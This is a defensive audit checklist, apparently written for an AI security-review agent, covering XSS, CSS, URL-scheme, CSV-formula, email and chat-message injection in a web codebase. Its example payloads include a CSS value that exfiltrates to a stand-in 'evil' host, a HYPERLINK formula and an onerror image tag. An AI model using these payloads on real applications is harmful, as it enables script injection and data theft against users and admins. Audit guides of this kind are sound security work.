---
description: Audit every path where untrusted text becomes markup, CSS, a URL, a CSV cell, a chat-app message, or an email body — `{@html}` / `innerHTML`, markdown renderers, server-rendered HTML, tenant branding as CSS, spreadsheet formula injection
---

Find every place text the project did not author is rendered as something other than inert text, and verify it is escaped, sanitised, or shape-validated.

## Goal

Modern frameworks escape `{value}` / `{{ value }}` / JSX text by default, so the classic reflected-XSS surface is usually small. The risk is in the escape hatches and in the **other** injection sinks an app accumulates. Start by listing who controls untrusted text here — each actor is a trust boundary:

- end users (comments, display names, titles, descriptions, captions, chat messages, `@mention` tokens);
- external parties (a supplier / customer uploading a document that gets OCR'd, a partner posting via webhook);
- co-tenant admins (white-label branding — colours, logo URL, product name — often served **unauthenticated** on a public route);
- **model output** (an LLM's response to an attacker-influenced prompt or document is untrusted text, not trusted copy);
- CMS editors (editorially controlled, but a schema change or a permissive rich-text serialiser lets raw HTML through).

<!-- Adapt: replace this list with the project's real actors and the fields each controls. -->

## What to check

1. **Raw-HTML escape hatches — ideally zero.** Grep for `{@html` (Svelte), `dangerouslySetInnerHTML` (React), `v-html` (Vue), `innerHTML =`, `insertAdjacentHTML`, `Html(` / `HtmlWidget(` (Flutter). For every hit, trace the source. User-, external-, or model-controlled text must pass through a sanitiser (DOMPurify or equivalent) **after** any markdown-to-HTML step, not before. Static / build-time strings are fine. A comment saying "never use `{@html}` here" is a good sign — confirm it's still true.

2. **Markdown / rich-text renderers.** Grep for `marked`, `markdown-it`, `mdsvex`, `remark` / `unified`, `@portabletext/*`, `flutter_markdown`. For each user- or model-content path: raw-HTML passthrough disabled or the output sanitised; link marks reject `javascript:` / `data:` schemes.

3. **Token / mention renderers.** A renderer that highlights `@mentions` or links must tokenise and bind each piece as text. The moment it concatenates a string and hands it to a raw-HTML sink, the message body is a script vector.

4. **Dynamic `href` / `src`.** Grep `href={` / `src={` (and framework equivalents). A user- or tenant-supplied URL (avatar, profile link, logo, website) must reject `javascript:` and `data:` schemes — on write **and** on read, since rows can predate the write-side validation or arrive from a public route.

5. **SVG.** SVG carries script. If users can upload an image, either the storage rejects the SVG MIME type, or the app only ever renders uploads via `<img src>` (no script execution), never inlined.

6. **Values written into CSS.** Tenant branding applied with `style.setProperty('--accent', value)` (or interpolated into a `<style>` block) is not HTML, but an unvalidated value escapes its declaration (`red; background: url(//evil/?c=`) and can exfiltrate via a CSS request or overlay the page. Confirm the shape validation (e.g. hex colour) on write is re-applied client-side, and that the public branding route returns only whitelisted fields.

7. **Server-rendered HTML.** Any route that emits HTML (an email-action confirm page, a hand-rendered API reference, an error page, a share-card renderer): every interpolation goes through an HTML-escape helper. None may gain an inline `<script>` or an external asset — that either breaks under the CSP or forces a CSP relaxation, which is the real regression.

8. **Spreadsheet formula injection.** A CSV / XLSX cell beginning `=`, `+`, `-`, `@`, tab or CR is executed as a formula by Excel and Sheets (`=HYPERLINK("http://evil","click")` as a name reaching an admin's spreadsheet is the live scenario). Find the project's safe-cell wrapper (or flag its absence) and grep every CSV writer — analytics exports, report builders, scheduled reports, the data-export bundle — to confirm each goes through it. A raw writer on an export path is High.

9. **Email bodies.** Every HTML-bodied email escapes interpolated user text, and deep links are built from configured base URLs, never from a value in the request (host-header injection).

10. **Chat-app notifications.** Slack Block Kit / Teams cards / Discord embeds containing user text: the text lands in a plain-text field, not a markdown block that lets a crafted name forge a button or a link in someone else's workspace.

11. **Display names everywhere.** Names render in dozens of surfaces (feed, comments, leaderboards, share cards, emails). One `{@html displayName}` makes every other check moot — confirm text rendering at each.

## Report

- **High** — user-, external-, model-, or co-tenant-controlled text reaches the DOM as HTML, a CSS declaration, or an unescaped server-rendered page; an export path with no formula-injection guard. Give the payload that proves it (`<img src=x onerror=alert(1)>` as a name; `red;background:url(//evil/?c=` as a brand colour; `=HYPERLINK(…)` as a cell).
- **Medium** — escaping present but bypassable (a markdown config that allows raw HTML; an `href` scheme check that accepts a borderline value); a CSP relaxation introduced to make a rendering path work.
- **Low** — correct today but structured so the next edit reintroduces the sink (a helper that returns sometimes-HTML, sometimes-text).

For each: `file:line`, the origin of the untrusted text (which actor controls it), the sink, and the missing escape.

## Useful starting points

- The components that render user / model content (chat, comments, assistant replies) — and the one that already sanitises correctly, as the canonical pattern
- The branding store and the public branding route
- Any server route that returns `text/html`
- The CSV / report export service
- Email templates and chat-notification adapters
- `docs/security.md` — search "XSS", "sanitise", "escape", "CSP"

## Delegate to

Use the `repo-security-auditor` agent: `"Audit every path where untrusted text becomes markup, CSS, a URL, a CSV cell, a chat-app message or an email body — raw-HTML sinks, markdown renderers, mention renderers, branding as CSS, server-rendered HTML, and formula injection on every export."`

Read-only. Report findings; don't patch without confirmation.

## Output → `reviews/`

Persist the findings to `reviews/audit-xss.md` (gitignored working notes — see `reviews/README.md`), not only to chat: one finding per entry with a `[ ]` status box, grouped by severity. If the file already exists from a prior run, update it in place — `[x]` resolved (with the fix commit), `[~]` deferred (with the reason) — rather than overwriting. The audit is otherwise read-only on the codebase; writing this one findings file is the allowed exception.
